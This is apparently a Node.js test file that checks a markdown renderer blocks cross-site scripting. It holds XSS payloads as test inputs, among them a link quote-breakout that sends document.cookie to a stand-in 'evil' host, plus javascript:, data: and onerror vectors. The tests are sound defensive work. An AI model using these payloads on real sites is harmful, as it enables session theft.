import { test } from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";
const { render, escape } = createRequire(import.meta.url)("../../priv/static/assets/qwen_markdown.js");

test("quote breakout in a link target cannot create an event handler (#44)", () => {
  const out = render(`[x](https://a"onmouseover="location='https://evil/?c='+document.cookie")`);
  assert.ok(!/<a [^>]*onmouseover/i.test(out), out);
  assert.ok(!/"onmouseover=/.test(out), out);
});

test("javascript: and data: targets are not links", () => {
  for (const u of ["javascript:alert(document.domain)", "JaVaScRiPt:alert(1)", "data:text/html,<script>1</script>", "//evil.example/x", "vbscript:x"]) {
    const out = render(`[click](${u})`);
    assert.ok(!/<a /.test(out), `${u} -> ${out}`);
    assert.ok(out.includes("click"));
  }
});

test("http(s) and same-origin paths still become links", () => {
  assert.match(render("[a](https://example.com/p?q=1&r=2)"), /<a href="https:\/\/example\.com\/p\?q=1&amp;r=2" target="_blank" rel="noopener noreferrer">a<\/a>/);
  assert.match(render("[a](/learn/chapter/1)"), /<a href="\/learn\/chapter\/1">a<\/a>/);
});

test("raw HTML is escaped, including quotes", () => {
  const out = render(`<img src=x onerror=alert(1)> "q" 'q'`);
  assert.ok(!out.includes("<img"));
  assert.ok(out.includes("&lt;img"));
  assert.equal(escape(`"'`), "&quot;&#39;");
});

test("bold, code and paragraph breaks still work", () => {
  assert.equal(render("**b** `c`\n\nnext"), "<strong>b</strong> <code>c</code><br><br>next");
});
